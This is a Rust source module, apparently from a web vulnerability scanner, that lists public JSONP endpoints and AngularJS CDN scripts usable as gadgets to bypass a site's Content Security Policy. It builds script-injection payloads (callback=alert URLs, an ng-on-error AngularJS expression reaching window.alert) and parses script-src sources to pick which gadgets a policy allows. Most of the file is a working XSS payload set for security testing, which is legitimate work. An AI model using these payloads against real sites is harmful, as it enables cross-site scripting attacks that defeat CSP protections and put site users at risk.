//! Public scripts that run a call of the injected markup's choice.
//!
//! A `script-src` that allows a host allows every script on it, and some hosts
//! serve one that calls a function named in its URL (JSONP, `onload=`) or a
//! framework that runs code from the page's markup. Each entry was seen to call
//! `alert` in Chrome under a policy that allows its host and nothing else, so
//! none needs `'unsafe-inline'` or `'unsafe-eval'`. Check a new one the same
//! way: many published gadgets need more than the host, or are dead.
//!
//! `'strict-dynamic'` turns host sources off, and no script here runs under it.

/// A script to load, and the markup it takes the code from.
#[derive(Debug, Clone, Copy)]
pub(crate) struct ScriptGadget {
    /// `https` URL without the scheme.
    url: &'static str,
    markup: &'static str,
}

const fn script(url: &'static str) -> ScriptGadget {
    ScriptGadget { url, markup: "" }
}

/// AngularJS 1.7 or later: `ng-on-*` runs an expression, and the event leads it
/// to `window` without `eval`.
const fn angular(url: &'static str) -> ScriptGadget {
    ScriptGadget {
        url,
        markup: "<div ng-app ng-csp><img src=x ng-on-error=$event.target.ownerDocument.defaultView.alert(1)></div>",
    }
}

static GADGETS: &[ScriptGadget] = &[
    script("www.google.com/complete/search?client=chrome&q=xss&callback=alert"),
    script("accounts.google.com/o/oauth2/revoke?callback=alert"),
    script("apis.google.com/js/platform.js?onload=alert"),
    script("maps.googleapis.com/maps/api/js?callback=alert"),
    script("maps.google.com/maps/api/js?callback=alert"),
    script("www.googleapis.com/discovery/v1/apis?callback=alert"),
    script("translate.googleapis.com/$discovery/rest?version=v3&callback=alert"),
    script(
        "www.blogger.com/feeds/5578653387562324002/posts/summary?alt=json-in-script&callback=alert",
    ),
    script("js.hcaptcha.com/1/api.js?onload=alert&render=explicit"),
    script("hcaptcha.com/1/api.js?onload=alert&render=explicit"),
    script("challenges.cloudflare.com/turnstile/v0/api.js?onload=alert&render=explicit"),
    script("graph.facebook.com/?id=1&callback=alert"),
    script("api.mixpanel.com/track/?data=e30=&callback=alert"),
    script("api.bing.com/qsonhs.aspx?type=cb&q=x&cb=alert"),
    script("api.flickr.com/services/feeds/photos_public.gne?format=json&jsoncallback=alert"),
    script("api.stackexchange.com/2.3/info?site=stackoverflow&callback=alert"),
    script("api.vk.com/method/wall.get?callback=alert"),
    script("en.wikipedia.org/w/api.php?action=query&format=json&callback=alert"),
    script("public-api.wordpress.com/rest/v1/sites/en.blog.wordpress.com?callback=alert"),
    script("vimeo.com/api/oembed.json?url=https://vimeo.com/76979871&callback=alert"),
    angular("ajax.googleapis.com/ajax/libs/angularjs/1.8.3/angular.min.js"),
    angular("cdnjs.cloudflare.com/ajax/libs/angular.js/1.8.3/angular.min.js"),
    angular("cdn.jsdelivr.net/npm/angular@1.8.3/angular.min.js"),
    angular("unpkg.com/angular@1.8.3/angular.min.js"),
    angular("code.angularjs.org/1.8.2/angular.min.js"),
    angular("www.google.com/recaptcha/about/js/main.min.js"),
];

impl ScriptGadget {
    /// Without quotes, which a filter may take.
    pub(crate) fn payload(&self) -> String {
        crate::scanning::markers::fill_markers(&format!(
            "<script src=https://{} class={{CLASS}}></script>{}",
            self.url, self.markup
        ))
    }
}

/// The gadgets that `source`, a source expression of a `script-src`, allows.
pub(crate) fn gadgets_allowed_by(source: &str) -> impl Iterator<Item = &'static ScriptGadget> {
    let source = HostSource::parse(source);
    GADGETS
        .iter()
        .filter(move |gadget| source.is_some_and(|source| source.allows(gadget.url)))
}

/// A scheme or host source, as far as `https` URLs on the default port go.
#[derive(Clone, Copy)]
struct HostSource<'a> {
    /// `None` allows any host.
    host: Option<&'a str>,
    /// With the leading `/`; empty allows any path.
    path: &'a str,
}

impl<'a> HostSource<'a> {
    fn parse(source: &'a str) -> Option<Self> {
        let any = Self {
            host: None,
            path: "",
        };
        // `http` allows the secure upgrade as well.
        if ["*", "https:", "http:"]
            .iter()
            .any(|all| source.eq_ignore_ascii_case(all))
        {
            return Some(any);
        }
        let rest = match source.split_once("://") {
            Some((scheme, rest)) => {
                let web = ["https", "http"]
                    .iter()
                    .any(|web| scheme.eq_ignore_ascii_case(web));
                web.then_some(rest)?
            }
            None => source,
        };
        let (authority, path) = rest.split_at(rest.find('/').unwrap_or(rest.len()));
        let (host, port) = authority.split_once(':').unwrap_or((authority, "443"));
        if host.is_empty() || !["443", "80", "*"].contains(&port) {
            return None;
        }
        Some(Self {
            host: (host != "*").then_some(host),
            path,
        })
    }

    fn allows(self, url: &str) -> bool {
        let (host, path) = url.split_at(url.find('/').unwrap_or(url.len()));
        let path = path.split('?').next().unwrap_or_default();
        self.host
            .is_none_or(|allowed| match allowed.strip_prefix('*') {
                Some(parent) => {
                    host.len() > parent.len()
                        && host[host.len() - parent.len()..].eq_ignore_ascii_case(parent)
                }
                None => host.eq_ignore_ascii_case(allowed),
            })
            && (self.path.is_empty()
                || path == self.path
                || (self.path.ends_with('/') && path.starts_with(self.path)))
    }
}

#[cfg(test)]
mod tests;
